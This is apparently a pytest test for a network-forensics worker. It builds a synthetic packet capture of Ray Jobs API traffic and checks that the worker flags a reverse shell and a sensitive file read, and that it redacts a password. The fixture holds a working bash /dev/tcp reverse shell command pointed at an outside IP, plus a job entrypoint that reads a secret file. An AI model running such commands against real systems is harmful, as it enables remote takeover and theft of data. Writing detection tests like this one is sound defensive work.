import json
import subprocess
import sys
from pathlib import Path

import pytest

pytest.importorskip('scapy.all')
from scapy.all import Ether, IP, TCP, Raw, wrpcap


def tcp_packet(src, sport, dst, dport, flags, seq, ack=0, payload=b'', ts=1.0):
    pkt = Ether() / IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags=flags, seq=seq, ack=ack)
    if payload:
        pkt = pkt / Raw(payload)
    pkt.time = ts
    return pkt


def add_http_exchange(packets, client, server, sport, method, path, request_body, response_body, base_ts):
    if request_body:
        request = method.encode() + b' ' + path.encode() + b' HTTP/1.1\r\nHost: ray.internal:8265\r\nContent-Type: application/json\r\nContent-Length: ' + str(len(request_body)).encode() + b'\r\n\r\n' + request_body
    else:
        request = method.encode() + b' ' + path.encode() + b' HTTP/1.1\r\nHost: ray.internal:8265\r\n\r\n'
    response = b'HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: ' + str(len(response_body)).encode() + b'\r\n\r\n' + response_body
    packets.extend([
        tcp_packet(client, sport, server, 8265, 'S', sport * 10, ts=base_ts),
        tcp_packet(server, 8265, client, sport, 'SA', sport * 20, sport * 10 + 1, ts=base_ts + .01),
        tcp_packet(client, sport, server, 8265, 'PA', sport * 10 + 1, sport * 20 + 1, request, base_ts + .02),
        tcp_packet(server, 8265, client, sport, 'PA', sport * 20 + 1, sport * 10 + 1 + len(request), response, base_ts + .03),
    ])


def test_ray_jobs_api_reverse_shell_and_sensitive_file_read_handoff(tmp_path):
    client = '172.31.30.230'
    server = '3.72.0.226'
    packets = []
    jobs_response = json.dumps([
        {'job_id': 'job-discovery', 'entrypoint': 'whoami', 'status': 'SUCCEEDED', 'driver_exit_code': 0},
        {'job_id': 'job-ls', 'entrypoint': 'ls', 'status': 'SUCCEEDED', 'driver_exit_code': 0},
    ], separators=(',', ':')).encode()
    add_http_exchange(packets, client, server, 40000, 'GET', '/api/jobs/', b'', jobs_response, 1.0)

    reverse_response = json.dumps({'submission_id': 'raysubmit_reverse', 'entrypoint': 'bash -i >& /dev/tcp/52.150.25.174/1337 0>&1', 'status': 'RUNNING'}, separators=(',', ':')).encode()
    add_http_exchange(packets, client, server, 40001, 'GET', '/api/jobs/raysubmit_reverse', b'', reverse_response, 2.0)

    post_body = json.dumps({'entrypoint': '/usr/bin/cat /home/secret.txt', 'runtime_env': {'env_vars': {'password': 'supersecret'}}}, separators=(',', ':')).encode()
    post_response = json.dumps({'submission_id': 'raysubmit_7WZE36LAkVxbNc1x'}, separators=(',', ':')).encode()
    add_http_exchange(packets, client, server, 40002, 'POST', '/api/jobs/', post_body, post_response, 3.0)

    pcap = tmp_path / 'ray.pcap'
    wrpcap(str(pcap), packets)
    out = tmp_path / 'out'
    worker = Path(__file__).resolve().parents[1] / 'macdfir_sidecar' / 'network_worker.py'
    result = subprocess.run([sys.executable, str(worker), str(pcap), str(out)], capture_output=True, text=True, timeout=60)
    assert result.returncode == 0, result.stderr + result.stdout

    rows = [json.loads(line) for line in (out / 'network_ray_jobs.jsonl').read_text().splitlines()]
    summaries = [row for row in rows if row['kind'] == 'ray_job_investigation_summary']
    reverse = next(row for row in summaries if row['reverse_shell_destinations'])
    assert reverse['answer_candidate'] == '52.150.25.174:1337'
    assert reverse['severity'] == 'critical'
    assert 'reverse_shell' in reverse['categories']
    file_read = next(row for row in summaries if '/home/secret.txt' in row['file_read_paths'])
    assert file_read['severity'] == 'high'
    assert 'sensitive_file_read' in file_read['categories']
    for row in summaries:
        assert (out / row['evidence_export']).exists()
        assert (out / row['analyst_handoff']).exists()
    evidence_text = (out / file_read['evidence_export']).read_text()
    assert 'supersecret' not in evidence_text
    assert '<redacted>' in evidence_text
    assert 'acceptance and reported job status are separate' in (out / file_read['analyst_handoff']).read_text()

    summary = json.loads((out / 'summary.json').read_text())
    assert summary['ray_job_rows'] == len(rows)
    assert summary['ray_reverse_shell_jobs'] >= 1
